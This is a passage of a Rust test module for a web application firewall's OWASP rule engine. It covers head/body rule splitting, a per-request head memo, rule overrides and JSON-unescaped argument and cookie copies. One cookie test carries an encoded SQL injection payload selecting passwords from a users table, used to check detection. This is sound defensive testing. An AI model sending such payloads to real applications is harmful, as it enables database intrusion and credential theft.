            requests.push(spread_ctx(&row.id, &row.payload(), index, &next, paranoia));
        }
        let mut seed = 0x9e37_79b9_7f4a_7c15_u64;
        for kind in 0..5 {
            for unicode in [false, true] {
                requests.push(prose_ctx(&mut seed, kind, unicode, paranoia));
            }
        }
        requests
    }

    /// T1: for every split rule, at paranoia level 4, over the corpus, the
    /// rule matches exactly when its head part or its body part does, and the
    /// body part of a head-only rule never does. Checked on the view of a whole
    /// body and on the body-phase view the structured-body scanner feeds.
    #[test]
    fn a_split_rule_matches_exactly_when_its_head_part_or_its_body_part_does() {
        let check = OWASPCheck::from_directory(&crs_dir());
        assert!(check.rules.len() > 200, "the shipped rule set must load");
        let (mut head_hits, mut body_hits, mut chained_hits, mut both) = (0usize, 0usize, 0usize, 0usize);
        let mut failures = Vec::new();
        for ctx in split_corpus(4) {
            let content_type = ctx.headers.get("content-type").map(String::as_str);
            let members = body_processors::StructuredBodyScanner::new().feed(content_type, &ctx.body_preview, 0);
            let views = [
                ("whole", RequestView::new(&ctx)),
                (
                    "window",
                    RequestView::with_window(&ctx, Some(members), Some(BodyWindow { offset: 0 })),
                ),
            ];
            for (label, view) in &views {
                for rule in &check.rules {
                    let RuleSplit::Split { head_only } = rule.split else {
                        failures.push(format!("{} is not split", rule.id));
                        continue;
                    };
                    let whole = rule.matches(view);
                    let head = rule.matches_part(view, Sides::HEAD);
                    let body = rule.matches_part(view, Sides::BODY);
                    if whole != (head || body) || (head_only && body) {
                        failures.push(format!(
                            "{} on {} ({label}): matches={whole} head={head} body={body} head_only={head_only}",
                            rule.id, ctx.req_id
                        ));
                    }
                    head_hits += usize::from(head);
                    body_hits += usize::from(body);
                    both += usize::from(head && body);
                    chained_hits += usize::from(whole && !rule.chain.is_empty());
                }
            }
        }
        assert!(failures.is_empty(), "{}", failures.join("\n"));
        assert!(
            head_hits > 100 && body_hits > 100 && both > 0 && chained_hits > 0,
            "the corpus must exercise both parts and the chains: head {head_hits}, body {body_hits}, \
             both {both}, chained {chained_hits}"
        );
    }

    /// Every shipped request rule splits; a rule whose chain link reads the
    /// body, or a response surface, does not.
    #[test]
    fn every_shipped_request_rule_splits_and_a_body_reading_link_does_not() {
        let check = OWASPCheck::from_directory(&crs_dir());
        let opaque: Vec<&str> = check
            .rules
            .iter()
            .filter(|rule| rule.split == RuleSplit::Opaque)
            .map(|rule| rule.id.as_str())
            .collect();
        assert!(opaque.is_empty(), "shipped rules evaluated in full: {opaque:?}");
        let head_only = check
            .rules
            .iter()
            .filter(|rule| rule.split == RuleSplit::Split { head_only: true })
            .count();
        assert!(
            head_only > 0 && head_only < check.rules.len(),
            "{head_only} head-only rules"
        );
        let chained = check.rules.iter().filter(|rule| !rule.chain.is_empty()).count();
        assert!(chained > 10, "the shipped chains are classified too: {chained}");

        let rule = |id: &str, field: &str, chain: &str| {
            format!(
                "  - id: {id}\n    name: t\n    category: test\n    severity: critical\n    paranoia: 1\n    \
                 field: {field}\n    operator: contains\n    value: mark\n{chain}    action: block\n"
            )
        };
        let link = |field: &str| {
            format!("    chain:\n      - field: {field}\n        operator: contains\n        value: mark\n")
        };
        let yaml = [
            "version: \"1.0\"\nrules:\n".to_owned(),
            rule("TEST-LINK-BODY", "method", &link("body")),
            rule("TEST-LINK-ARGS", "method", &link("args")),
            rule("TEST-LINK-XML", "query", &link("xml_text")),
            rule("TEST-LINK-HEADER", "args", &link("header:x-a")),
            rule("TEST-LINK-MATCHED", "args", &link("matched_value")),
            rule("TEST-BODY", "body", ""),
            rule("TEST-QUERY", "query", ""),
            rule("TEST-NAMED", "files+header:x-filename", ""),
            rule("TEST-RESPONSE", "response_body", ""),
        ]
        .concat();
        let check = OWASPCheck::from_yaml(&yaml);
        let split_of = |id: &str| {
            check
                .rules
                .iter()
                .chain(&check.response_rules)
                .find(|rule| rule.id == id)
                .map(|rule| rule.split)
        };
        let split = |head_only| Some(RuleSplit::Split { head_only });
        assert_eq!(split_of("TEST-LINK-BODY"), Some(RuleSplit::Opaque));
        assert_eq!(split_of("TEST-LINK-ARGS"), Some(RuleSplit::Opaque));
        assert_eq!(split_of("TEST-LINK-XML"), Some(RuleSplit::Opaque));
        assert_eq!(split_of("TEST-LINK-HEADER"), split(false));
        assert_eq!(split_of("TEST-LINK-MATCHED"), split(false));
        assert_eq!(split_of("TEST-BODY"), split(false));
        assert_eq!(split_of("TEST-QUERY"), split(true));
        assert_eq!(split_of("TEST-NAMED"), split(false));
        assert_eq!(split_of("TEST-RESPONSE"), Some(RuleSplit::Opaque));
    }

    /// Every surface a rule can name is on one side, as the compile-time
    /// assertion requires; this pins which.
    #[test]
    fn every_named_surface_is_on_the_side_it_is_read_from() {
        let head = [
            "path",
            "path_xss",
            "path_raw",
            "query",
            "args_get",
            "args_get_names",
            "cookies",
            "cookies_names",
            "headers",
            "user_agent",
            "referer",
        ];
        let body = [
            "args_post",
            "args_post_names",
            "body",
            "xml_text",
            "xml_attrs",
            "files",
            "files_names",
            "multipart_part_headers",
        ];
        for (name, bits) in Surfaces::NAMED {
            let expected = if head.contains(&name) {
                Sides::HEAD
            } else if body.contains(&name) {
                Sides::BODY
            } else {
                // `args` and `args_names`: one bit on each side.
                Sides::HEAD.union(Sides::BODY)
            };
            assert_eq!(Sides::of(Surfaces(bits)), expected, "{name}");
        }
        assert_eq!(Surfaces::HEAD_SIDE & Surfaces::BODY_SIDE, 0);
        assert_eq!(Surfaces::HEAD_SIDE | Surfaces::BODY_SIDE, Surfaces::DECLARED);
        assert_eq!(Surfaces::NAMED_BITS, Surfaces::DECLARED);
    }

    /// A body split into windows: the first `FIRST_WINDOW` bytes, then
    /// `WINDOW` bytes at a time.
    const FIRST_WINDOW: usize = 256;
    const WINDOW: usize = 64;

    fn windows(body: &[u8]) -> Vec<(u64, Bytes)> {
        let mut out = Vec::new();
        let mut start = 0usize;
        while start < body.len() {
            let len = if start == 0 { FIRST_WINDOW } else { WINDOW };
            let end = body.len().min(start + len);
            out.push((
                start as u64,
                Bytes::copy_from_slice(body.get(start..end).unwrap_or_default()),
            ));
            start = end;
        }
        out
    }

    /// What one evaluation decided, compared field by field.
    type Verdict = Option<(Option<String>, String, String)>;

    /// One request as the engine evaluates it: the header phase without the
    /// body, then each window of the body through one structured-body scanner.
    /// With `shared`, every evaluation uses one head memo; without it, every
    /// rule is evaluated in full each time.
    fn evaluate_request(check: &OWASPCheck, ctx: &RequestCtx, shared: bool) -> Vec<Verdict> {
        let verdict = |result: Option<DetectionResult>| result.map(|r| (r.rule_id, r.rule_name, r.detail));
        let mut memo = CrsHeadMemo::new();
        let mut scanner = body_processors::StructuredBodyScanner::new();
        let content_type = ctx.headers.get("content-type").map(String::as_str);
        let mut head = ctx.clone();
        head.body_preview = Bytes::new();
        let mut out = vec![verdict(check.check_with_body(
            &head,
            None,
            None,
            shared.then_some(&mut memo),
        ))];
        for (offset, bytes) in windows(&ctx.body_preview) {
            let mut window = ctx.clone();
            window.body_preview = bytes;
            let members = scanner.feed(content_type, &window.body_preview, offset);
            out.push(verdict(check.check_with_body(
                &window,
                Some(members),
                Some(BodyWindow { offset }),
                shared.then_some(&mut memo),
            )));
        }
        out
    }

    /// The audit lines without their timestamps.
    fn audit_lines(text: &str) -> Vec<String> {
        text.lines()
            .map(|line| line.split_once("] ").map_or(line, |(_, rest)| rest).to_owned())
            .collect()
    }

    fn with_audit(check: OWASPCheck) -> (OWASPCheck, crate::audit_log::AuditLogWorker) {
        let sink = Arc::new(AuditLogSink::new(&waf_common::AuditLogConfig {
            enabled: true,
            ..waf_common::AuditLogConfig::default()
        }));
        let worker = sink.take_worker().expect("worker taken once");
        (check.with_audit_log(Some(sink)), worker)
    }

    /// Evaluate `ctx` with the memo and in full, and return the failures:
    /// verdicts or audit records that differ. `blocks` counts the evaluations
    /// that returned a result.
    fn memo_parity(
        check: &OWASPCheck,
        worker: &mut crate::audit_log::AuditLogWorker,
        ctx: &RequestCtx,
        blocks: &mut usize,
    ) -> Option<String> {
        let memoised = evaluate_request(check, ctx, true);
        let memoised_log = audit_lines(&worker.drain_to_string());
        let reference = evaluate_request(check, ctx, false);
        let reference_log = audit_lines(&worker.drain_to_string());
        *blocks += reference.iter().filter(|v| v.is_some()).count();
        if memoised != reference {
            return Some(format!(
                "{}: verdicts differ\n  memo {memoised:?}\n  full {reference:?}",
                ctx.req_id
            ));
        }
        (memoised_log != reference_log).then(|| {
            format!(
                "{}: audit records differ\n  memo {memoised_log:#?}\n  full {reference_log:#?}",
                ctx.req_id
            )
        })
    }

    /// T2 at the check: 50 attack and 50 benign `tests/lane2/` requests, each
    /// a header phase and its body windows, give the same verdict and the same
    /// audit record in every evaluation with the head memo as evaluated in
    /// full — at paranoia levels 1 and 4, and with anomaly scoring off.
    #[test]
    fn the_head_memo_changes_no_verdict_and_no_audit_record_over_the_corpus() {
        let rows = lane2_rows();
        let attacks = rows.iter().filter(|row| row.attack).take(50);
        let benign = rows.iter().filter(|row| !row.attack).take(50);
        let picked: Vec<&CorpusRow> = attacks.chain(benign).collect();
        assert_eq!(picked.len(), 100);
        let scoring_off = OwaspConfig {
            anomaly_scoring: false,
            ..OwaspConfig::default()
        };
        let mut failures = Vec::new();
        let mut blocks = 0usize;
        for (config, paranoia) in [
            (OwaspConfig::default(), 1),
            (OwaspConfig::default(), 4),
            (scoring_off, 1),
        ] {
            let (check, mut worker) = with_audit(OWASPCheck::from_directory(&crs_dir()).with_config(&config));
            for row in &picked {
                let ctx = row_ctx(row, paranoia);
                failures.extend(memo_parity(&check, &mut worker, &ctx, &mut blocks));
            }
        }
        assert!(failures.is_empty(), "{}", failures.join("\n"));
        assert!(blocks > 50, "the corpus must reach verdicts: {blocks}");
    }

    /// Rules built for the scoring cases of T2.
    fn scoring_rules() -> String {
        let rule = |id: &str, severity: &str, field: &str, mark: &str, action: &str| {
            format!(
                "  - id: {id}\n    name: {id}\n    category: test\n    severity: {severity}\n    \
                 paranoia: 1\n    field: {field}\n    operator: contains\n    value: {mark}\n    \
                 action: {action}\n"
            )
        };
        [
            "version: \"1.0\"\nrules:\n".to_owned(),
            rule("TEST-HEAD-LOG", "warning", "header_referer", "memo-head-mark", "log"),
            rule("TEST-HEAD-WARN", "warning", "header_referer", "memo-head-mark", "block"),
            rule("TEST-BODY-WARN", "warning", "body", "memo-body-mark", "block"),
            rule(
                "TEST-HEAD-CRIT",
                "critical",
                "user_agent",
                "memo-critical-mark",
                "block",
            ),
            rule("TEST-DENY", "critical", "args", "memo-deny-mark", "deny"),
        ]
        .concat()
    }

    /// A request whose head and body carry the scoring marks named.
    fn memo_scoring_ctx(
        id: &str,
        referer: &str,
        user_agent: &str,
        query: &str,
        body: &str,
        log_only: bool,
    ) -> RequestCtx {
        let mut ctx = make_ctx("POST", "/api/notes", 0);
        ctx.req_id = id.to_owned();
        ctx.query = query.to_owned();
        ctx.headers.insert("host".to_owned(), "example.com".to_owned());
        ctx.headers.insert("referer".to_owned(), referer.to_owned());
        ctx.headers.insert("user-agent".to_owned(), user_agent.to_owned());
        set_body(&mut ctx, Some("text/plain"), body);
        let mut host = HostConfig::clone(&ctx.host_config);
        host.log_only_mode = log_only;
        ctx.host_config = Arc::new(host);
        ctx
    }

    /// T2's scoring cases: a header warning and a body warning that reach the
    /// threshold only together, in a window after the first; a header-only
    /// critical on a `log_only` host, reported in every window as before; a
    /// `deny` rule; and anomaly scoring off. Each gives the same verdict and
    /// audit record with the memo as without it.
    #[test]
    fn the_head_memo_keeps_every_scoring_case_as_it_was() {
        let filler = FILLER_BODY.repeat(3);
        // The body mark opens the fourth window, after the header phase and
        // three windows without it.
        let mut late_body: String = FILLER_BODY.chars().cycle().take(FIRST_WINDOW + 2 * WINDOW).collect();
        late_body.push_str("memo-body-mark and the rest of the note.");
        let cases = [
            memo_scoring_ctx(
                "together",
                "https://example.com/memo-head-mark",
                "Mozilla/5.0",
                "",
                &late_body,
                false,
            ),
            memo_scoring_ctx(
                "critical",
                "https://example.com/",
                "memo-critical-mark",
                "",
                &filler,
                true,
            ),
            memo_scoring_ctx(
                "deny",
                "https://example.com/memo-head-mark",
                "Mozilla/5.0",
                "a=memo-deny-mark",
                &filler,
                false,
            ),
        ];
        let scoring_off = OwaspConfig {
            anomaly_scoring: false,
            ..OwaspConfig::default()
        };
        for config in [OwaspConfig::default(), scoring_off] {
            let (check, mut worker) = with_audit(OWASPCheck::from_yaml(&scoring_rules()).with_config(&config));
            assert_eq!(check.rule_count(), 5);
            for ctx in &cases {
                let mut blocks = 0;
                assert_eq!(memo_parity(&check, &mut worker, ctx, &mut blocks), None);
            }
            // The cases decide what they were built to decide.
            let rule_ids = |ctx: &RequestCtx| -> Vec<Option<String>> {
                evaluate_request(&check, ctx, true)
                    .into_iter()
                    .map(|verdict| verdict.and_then(|(id, _, _)| id))
                    .collect()
            };
            let [together, critical, deny] = &cases;
            let every = |ctx: &RequestCtx, id: &str| {
                let ids = rule_ids(ctx);
                assert!(ids.len() > 5, "a header phase and several windows: {ids:?}");
                assert!(
                    ids.iter().all(|got| got.as_deref() == Some(id)),
                    "{id} in every evaluation: {ids:?}"
                );
            };
            every(critical, "TEST-HEAD-CRIT");
            if config.anomaly_scoring {
                let blocked: Vec<bool> = rule_ids(together).iter().map(Option::is_some).collect();
                assert_eq!(
                    blocked,
                    [false, false, false, false, true],
                    "only the window with the body mark"
                );
                every(deny, "TEST-DENY");
            }
            let _ = worker.drain_to_string();
        }
    }

    /// A browser request with a text body of ten windows.
    fn ten_window_ctx(req_id: &str) -> RequestCtx {
        let mut ctx = make_ctx("POST", "/api/notes", 0);
        ctx.req_id = req_id.to_owned();
        ctx.query = "page=2&sort=recent".to_owned();
        for (name, value) in [
            ("host", "example.com"),
            (
                "user-agent",
                "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36",
            ),
            ("accept", "text/html,application/xhtml+xml"),
            ("accept-language", "en-US,en;q=0.9"),
            ("referer", "https://example.com/notes"),
            ("cookie", "session=abc123; theme=dark"),
        ] {
            ctx.headers.insert(name.to_owned(), value.to_owned());
        }
        let body: String = FILLER_BODY.chars().cycle().take(FIRST_WINDOW + 9 * WINDOW).collect();
        set_body(&mut ctx, Some("text/plain"), &body);
        ctx
    }

    /// Head-side value tests made by one request's evaluations; `memo` is
    /// shared by all of them, as the engine shares it.
    fn head_tests_of(check: &OWASPCheck, ctx: &RequestCtx, memo: &mut CrsHeadMemo) -> (u64, Vec<Verdict>) {
        let before = head_value_tests();
        let verdict = |result: Option<DetectionResult>| result.map(|r| (r.rule_id, r.rule_name, r.detail));
        let mut scanner = body_processors::StructuredBodyScanner::new();
        let content_type = ctx.headers.get("content-type").map(String::as_str);
        let mut head = ctx.clone();
        head.body_preview = Bytes::new();
        let mut out = vec![verdict(check.check_with_body(&head, None, None, Some(&mut *memo)))];
        for (offset, bytes) in windows(&ctx.body_preview) {
            let mut window = ctx.clone();
            window.body_preview = bytes;
            let members = scanner.feed(content_type, &window.body_preview, offset);
            out.push(verdict(check.check_with_body(
                &window,
                Some(members),
                Some(BodyWindow { offset }),
                Some(&mut *memo),
            )));
        }
        (head_value_tests() - before, out)
    }

    /// T3: a header phase and ten body windows test the head values once, in
    /// the header phase; every later window reuses each rule's head part.
    #[test]
    fn a_header_phase_and_ten_windows_test_the_head_values_once() {
        let check = OWASPCheck::from_directory(&crs_dir()).with_config(&OwaspConfig::default());
        let ctx = ten_window_ctx("ten-windows");
        assert_eq!(windows(&ctx.body_preview).len(), 10);
        let mut head = ctx.clone();
        head.body_preview = Bytes::new();
        let before = head_value_tests();
        assert!(check.check_with_body(&head, None, None, None).is_none());
        let once = head_value_tests() - before;
        assert!(once > 100, "one evaluation tests the head values: {once}");

        let (tests, verdicts) = head_tests_of(&check, &ctx, &mut CrsHeadMemo::new());
        assert!(verdicts.iter().all(Option::is_none), "{verdicts:?}");
        assert_eq!(
            tests, once,
            "a header phase and 10 windows made {tests} head-value tests; one evaluation makes {once}"
        );
    }

    /// T4: a head that changes between windows clears the memo, and the next
    /// window evaluates the new head, exactly as a full evaluation does.
    #[test]
    fn a_head_changed_between_windows_is_evaluated_afresh() {
        let check = OWASPCheck::from_directory(&crs_dir()).with_config(&OwaspConfig::default());
        let attack = lane2_rows()
            .into_iter()
            .find(|row| row.id == "sqli-001")
            .expect("the corpus has sqli-001");
        let ctx = ten_window_ctx("changed-head");
        let mut memo = CrsHeadMemo::new();
        let (_, verdicts) = head_tests_of(&check, &ctx, &mut memo);
        assert!(verdicts.iter().all(Option::is_none), "{verdicts:?}");

        let mut changed = ctx.clone();
        changed.query.clone_from(&attack.query);
        changed.body_preview = Bytes::copy_from_slice(FILLER_BODY.as_bytes());
        let mut scanner = body_processors::StructuredBodyScanner::new();
        let members = scanner.feed(Some("text/plain"), &changed.body_preview, 0);
        let before = head_value_tests();
        let memoised = check.check_with_body(&changed, Some(members), Some(BodyWindow { offset: 0 }), Some(&mut memo));
        assert!(head_value_tests() > before, "the new head is evaluated");
        let members = body_processors::StructuredBodyScanner::new().feed(Some("text/plain"), &changed.body_preview, 0);
        let reference = check.check_with_body(&changed, Some(members), Some(BodyWindow { offset: 0 }), None);
        assert!(reference.is_some(), "the changed head blocks");
        assert_eq!(memoised.map(|r| r.detail), reference.map(|r| r.detail));
    }

    /// One rule on `args`, so an override and the counter concern it alone.
    const ONE_ARGS_RULE: &str = "version: \"1.0\"\nrules:\n  - id: TEST-ARGS\n    name: t\n    \
        category: test\n    severity: critical\n    paranoia: 1\n    field: args\n    operator: contains\n    \
        value: memo-probe-mark\n    action: block\n";

    fn one_window(ctx: &RequestCtx, check: &OWASPCheck, memo: &mut CrsHeadMemo, offset: u64) -> Option<String> {
        let mut window = ctx.clone();
        window.body_preview = Bytes::copy_from_slice(FILLER_BODY.as_bytes());
        let members = body_processors::StructuredBodyScanner::new().feed(Some("text/plain"), &window.body_preview, 0);
        check
            .check_with_body(&window, Some(members), Some(BodyWindow { offset }), Some(memo))
            .and_then(|r| r.rule_id)
    }

    /// Every input the head fingerprint covers, changed between two windows of
    /// one request, makes the next window recompute the head parts; an
    /// unchanged request does not.
    #[test]
    fn every_fingerprint_input_changed_between_windows_forces_a_recompute() {
        type Mutation = (&'static str, fn(&mut RequestCtx));
        let check = OWASPCheck::from_directory(&crs_dir()).with_config(&OwaspConfig::default());
        let base = ten_window_ctx("fingerprint-inputs");
        let mutations: [Mutation; 10] = [
            ("req_id", |c| c.req_id = "fingerprint-inputs-2".to_owned()),
            ("method", |c| c.method = "PUT".to_owned()),
            ("path", |c| c.path = "/api/notes/2".to_owned()),
            ("query", |c| c.query = "page=3&sort=recent".to_owned()),
            ("content_length", |c| c.content_length += 1),
            ("header value", |c| {
                c.headers
                    .insert("user-agent".to_owned(), "Mozilla/5.0 changed".to_owned());
            }),
            ("header added", |c| {
                c.headers.insert("x-added".to_owned(), "1".to_owned());
            }),
            ("header renamed", |c| {
                if let Some(value) = c.headers.remove("referer") {
                    c.headers.insert("referrer".to_owned(), value);
                }
            }),
            ("header removed", |c| {
                c.headers.remove("accept");
            }),
            ("cookie value", |c| {
                c.headers
                    .insert("cookie".to_owned(), "session=abc124; theme=dark".to_owned());
            }),
        ];
        let mut stale = Vec::new();
        for (label, mutate) in mutations {
            let mut memo = CrsHeadMemo::new();
            let _ = head_tests_of(&check, &base, &mut memo);
            let mut changed = base.clone();
            mutate(&mut changed);
            let before = head_value_tests();
            let _ = one_window(&changed, &check, &mut memo, 4096);
            if head_value_tests() == before {
                stale.push(label);
            }
        }
        assert!(
            stale.is_empty(),
            "the memo was reused after these inputs changed: {stale:?}"
        );

        let mut memo = CrsHeadMemo::new();
        let _ = head_tests_of(&check, &base, &mut memo);
        let before = head_value_tests();
        let _ = one_window(&base, &check, &mut memo, 4096);
        assert_eq!(head_value_tests(), before, "an unchanged request reuses the memo");
    }

    /// T4: an override that disables a rule between windows takes effect in
    /// the next window, and one that enables it again restores it; a rule
    /// first enabled after the header phase has its head part computed then.
    #[test]
    fn an_override_between_windows_takes_effect_in_the_next_window() {
        let check = OWASPCheck::from_yaml(ONE_ARGS_RULE).with_config(&OwaspConfig::default());
        let mut ctx = ten_window_ctx("override");
        ctx.query = "q=memo-probe-mark".to_owned();
        let mut head = ctx.clone();
        head.body_preview = Bytes::new();
        let disable = [override_spec("TEST-ARGS", None, RuleState::Disabled)];
        let expected = Some("TEST-ARGS".to_owned());

        let mut memo = CrsHeadMemo::new();
        let verdict = check.check_with_body(&head, None, None, Some(&mut memo));
        assert_eq!(verdict.and_then(|r| r.rule_id), expected);
        let _ = check.load_overrides(&disable);
        assert_eq!(
            one_window(&ctx, &check, &mut memo, 256),
            None,
            "disabled in the next window"
        );
        let _ = check.load_overrides(&[]);
        let before = head_value_tests();
        assert_eq!(one_window(&ctx, &check, &mut memo, 320), expected, "enabled again");
        assert_eq!(head_value_tests(), before, "its head part was already known");

        // Disabled from the start: the header phase does not compute it, the
        // first window after enabling does, and later windows reuse it.
        let mut memo = CrsHeadMemo::new();
        let _ = check.load_overrides(&disable);
        let before = head_value_tests();
        assert!(check.check_with_body(&head, None, None, Some(&mut memo)).is_none());
        assert_eq!(head_value_tests(), before, "a disabled rule tests nothing");
        let _ = check.load_overrides(&[]);
        assert_eq!(one_window(&ctx, &check, &mut memo, 256), expected);
        let computed = head_value_tests();
        assert!(computed > before, "computed when first needed");
        assert_eq!(one_window(&ctx, &check, &mut memo, 320), expected);
        assert_eq!(head_value_tests(), computed, "and reused after");
    }

    /// A memo kept across two requests with identical heads is cleared for
    /// the second, because the request id is part of its key; and a memo
    /// filled by one rule list is cleared for another.
    #[test]
    fn a_memo_never_carries_over_to_another_request_or_rule_list() {
        let check = OWASPCheck::from_directory(&crs_dir()).with_config(&OwaspConfig::default());
        let first = ten_window_ctx("request-a");
        let mut memo = CrsHeadMemo::new();
        let (once, _) = head_tests_of(&check, &first, &mut memo);
        assert!(once > 0);
        let key = memo.key;

        let mut second = first.clone();
        second.req_id = "request-b".to_owned();
        let (again, _) = head_tests_of(&check, &second, &mut memo);
        assert_eq!(again, once, "the second request recomputes every head part");
        assert_ne!(memo.key, key, "under its own key");

        let other = OWASPCheck::from_directory(&crs_dir()).with_config(&OwaspConfig::default());
        assert_ne!(other.generation, check.generation);
        let (other_tests, _) = head_tests_of(&other, &second, &mut memo);
        assert_eq!(other_tests, once, "another rule list recomputes too");
    }

    /// The engine keeps one head memo per request in its inspection state: a
    /// header phase and ten body windows through the engine test the head
    /// values as often as one evaluation does. The engine here loads the
    /// minimal pack, selected explicitly, which is enough to see the memo
    /// shared.
    #[tokio::test]
    async fn the_engine_shares_one_head_memo_across_a_request() {
        let db = waf_storage::Database::connect_lazy_for_tests().expect("a lazy database");
        let engine = crate::engine::WafEngine::new(
            Arc::new(db),
            crate::engine::WafEngineConfig {
                owasp: OwaspConfig {
                    rule_pack: waf_common::RulePack::Minimal,
                    ..OwaspConfig::default()
                },
                ..crate::engine::WafEngineConfig::default()
            },
        );
        let check = engine.owasp_check();
        assert!(check.rule_count() > 0);
        let ctx = ten_window_ctx("engine-memo");
        let mut request = ctx.clone();
        request.body_preview = Bytes::new();
        let mut host = HostConfig::clone(&request.host_config);
        host.guard_status = true;
        request.host_config = Arc::new(host);

        let before = head_value_tests();
        assert!(check.check_with_body(&request, None, None, None).is_none());
        let once = head_value_tests() - before;
        assert!(once > 0, "one evaluation tests head values");

        let before = head_value_tests();
        let mut state = engine.new_content_inspection_state();
        assert!(engine.inspect_with_state(&mut request, &mut state).await.is_allowed());
        for (offset, bytes) in windows(&ctx.body_preview) {
            request.body_preview = bytes;
            let decision = engine
                .inspect_body_window(&mut request, &mut state, BodyWindow { offset })
                .await;
            assert!(decision.is_allowed(), "{decision:?}");
        }
        assert_eq!(
            head_value_tests() - before,
            once,
            "the engine reused the memo in every window"
        );
    }

    // ── B60: JSON-unescaped copies of ARGS and cookie values ─────────────────

    /// A backslash, spelled so no test string reads as an escape.
    const BS: &str = "\x5c";

    fn arg(name: &str, value: &str) -> Arg {
        Arg {
            name: name.to_owned(),
            value: value.to_owned(),
        }
    }

    /// One copy per member that holds an escape, under the member's name,
    /// after every original and in the originals' order; `ARGS_NAMES` reads
    /// the originals alone.
    #[test]
    fn json_unescaped_copies_follow_every_original_under_its_name() {
        let query = format!("a=1&v=x%5Cu0027y&b=2&w=line%5Cnnext&t={BS}u0041");
        let list = ArgList::new(decode_args(&query));
        assert_eq!(list.originals, 5);
        assert_eq!(
            list.members,
            [
                arg("a", "1"),
                arg("v", &format!("x{BS}u0027y")),
                arg("b", "2"),
                arg("w", &format!("line{BS}nnext")),
                arg("t", &format!("{BS}u0041")),
                arg("v", "x'y"),
                arg("w", "line\nnext"),
                arg("t", "A"),
            ]
        );
        assert_eq!(list.values().count(), 8);
        assert_eq!(list.names().collect::<Vec<_>>(), ["a", "v", "b", "w", "t"]);

        // No escape, or one that decodes to itself, makes no copy.
        let plain = ArgList::new(decode_args(&format!("a=%27x%27&b=ends{BS}")));
        assert_eq!(plain.members.len(), plain.originals);
        assert_eq!(plain.originals, 2);
    }

    /// The copies are made of what the member cap kept, the fold member
    /// included, so a collection holds at most twice its capped size.
    #[test]
    fn json_unescaped_copies_are_made_after_the_member_cap_and_fold() {
        use waf_common::MAX_FORM_ARGS;
        let surface = (0..MAX_FORM_ARGS + 10)
            .map(|i| format!("k{i}=%5Cu0041{i}"))
            .collect::<Vec<_>>()
            .join("&");
        let list = ArgList::new(decode_args(&surface));
        assert_eq!(list.originals, MAX_FORM_ARGS, "the cap holds");
        assert_eq!(
            list.members.len(),
            2 * MAX_FORM_ARGS,
            "one copy per kept member, fold included"
        );
        assert_eq!(list.names().count(), MAX_FORM_ARGS);
        let fold_copy = list.members.last().expect("the fold's copy is last");
        assert!(fold_copy.name.is_empty(), "the fold copy keeps the fold's empty name");
        assert!(
            fold_copy
                .value
                .ends_with(&format!("k{}=A{}", MAX_FORM_ARGS + 9, MAX_FORM_ARGS + 9)),
            "the fold is unescaped to its last member: {}",
            fold_copy.value
        );
        assert!(
            list.members
                .iter()
                .zip(list.members.iter().skip(list.originals))
                .all(|(original, copy)| copy.value.len() <= original.value.len()),
            "a copy is never longer than its original"
        );
    }

    /// The copies are owned by the view and keep one address for its life,
    /// distinct from every other value, which is what the transform memo keys
    /// on; a rule whose transform chain is memoised reads a copy correctly.
    #[test]
    fn json_unescaped_copies_keep_one_address_for_the_view() {
        let mut ctx = make_ctx("GET", "/", 0);
        // Two members whose copies have the same length as each other.
        ctx.query = "a=X%5Cu0027Y&b=Z%5Cu0022W".into();
        ctx.headers.insert("cookie".into(), "p=Q%5Cu0027R; s=plain".into());
        let view = RequestView::new(&ctx);
        let addresses = |view: &RequestView<'_>| -> Vec<(usize, usize)> {
            view.args_get()
                .values()
                .chain(view.request_cookies())
                .map(|value| (value.as_ptr() as usize, value.len()))
                .collect()
        };
        let first = addresses(&view);
        assert_eq!(
            first.len(),
            4 + 3,
            "two members and two copies, two cookies and one copy"
        );
        assert_eq!(addresses(&view), first, "every value keeps its address");
        let mut distinct = first.clone();
        distinct.sort_unstable();
        distinct.dedup();
        assert_eq!(distinct.len(), first.len(), "no two values share an address");

        let yaml = |needle: &str| {
            format!(
                "version: \"1.0\"\nrules:\n  - id: TEST-COPY\n    name: t\n    category: test\n    \
                 severity: critical\n    paranoia: 1\n    field: args+cookies\n    operator: contains\n    \
                 value: \"{needle}\"\n    transform:\n      - lowercase\n    action: block\n"
            )
        };
        assert!(
            OWASPCheck::from_yaml(&yaml("x'y")).check(&ctx).is_some(),
            "ARGS_GET copy"
        );
        assert!(
            OWASPCheck::from_yaml(&yaml("z\\\"w")).check(&ctx).is_some(),
            "second copy"
        );
        assert!(OWASPCheck::from_yaml(&yaml("q'r")).check(&ctx).is_some(), "cookie copy");
        assert!(OWASPCheck::from_yaml(&yaml("x'w")).check(&ctx).is_none());
    }

    /// Names are not unescaped (lead decision L7): neither `ARGS_NAMES` nor
    /// `REQUEST_COOKIES_NAMES` reads a copy.
    #[test]
    fn names_get_no_json_unescaped_copy() {
        let mut ctx = make_ctx("GET", "/", 0);
        ctx.query = "k%5Cu0027=v%5Cu0027".into();
        ctx.headers.insert("cookie".into(), "c%5Cu0027=1".into());
        let fires = |field: &str| OWASPCheck::from_yaml(&single_rule_yaml(field, "contains", "\"'\"")).check(&ctx);
        assert!(fires("args").is_some(), "the value's copy is read");
        assert!(fires("args_names").is_none(), "a name is not unescaped");
        assert!(fires("cookies_names").is_none(), "nor is a cookie name");
        assert!(fires("cookies").is_none(), "a cookie with no value has no copy");
    }

    /// A cookie value is percent-decoded once, then unescaped once; a value
    /// with no escape gets no copy, whatever its encoding.
    #[test]
    fn cookie_copies_are_percent_decoded_then_unescaped() {
        assert_eq!(
            cookie_json_unescaped("%7B%22id%22%3A%221%5Cu0027+x%22%7D").as_deref(),
            Some("{\"id\":\"1' x\"}")
        );
        assert_eq!(cookie_json_unescaped(&format!("a{BS}u0041")).as_deref(), Some("aA"));
        assert_eq!(cookie_json_unescaped("%27plain%27+text"), None);
        assert_eq!(cookie_json_unescaped("abc123"), None);
        // Once only: an escaped backslash stays one backslash.
        assert_eq!(
            cookie_json_unescaped("%5C%5Cu0027").as_deref(),
            Some(format!("{BS}u0027").as_str())
        );

        let checker = OWASPCheck::from_directory(&crs_dir());
        let mut ctx = make_ctx("GET", "/", 0);
        ctx.headers.insert(
            "cookie".into(),
            "sid=1; prefs=%7B%22id%22%3A%221%5Cu0027%20%5Cu0055NION%20%5Cu0053ELECT%20password%20FROM%20users--%20-%22%7D"
                .into(),
        );
        assert!(
            fires(&checker, "CRS-942100", &ctx),
            "the cookie copy reaches the SQLi rules"
        );
    }

